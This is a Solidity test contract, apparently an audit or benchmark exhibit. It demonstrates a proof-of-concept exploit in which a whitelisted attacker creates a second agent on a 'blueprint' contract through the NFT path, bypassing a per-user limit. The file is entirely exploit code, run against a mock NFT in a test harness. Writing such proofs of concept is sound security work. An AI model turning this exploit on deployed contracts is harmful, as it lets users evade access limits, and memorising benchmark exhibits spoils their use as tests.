// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        MockERC721 nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        bytes32 pid1 = keccak256("whitelist-first-project");
        bytes32 pid2 = keccak256("nft-second-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";

        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(pid1, proposal, address(0), url, 1);
        assertTrue(req1 != bytes32(0), "first whitelist agent failed");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid2,
            proposal,
            address(0),
            url,
            2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserCreatesSecondAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(attacker), pid2, "second agent was not created");
    }
}
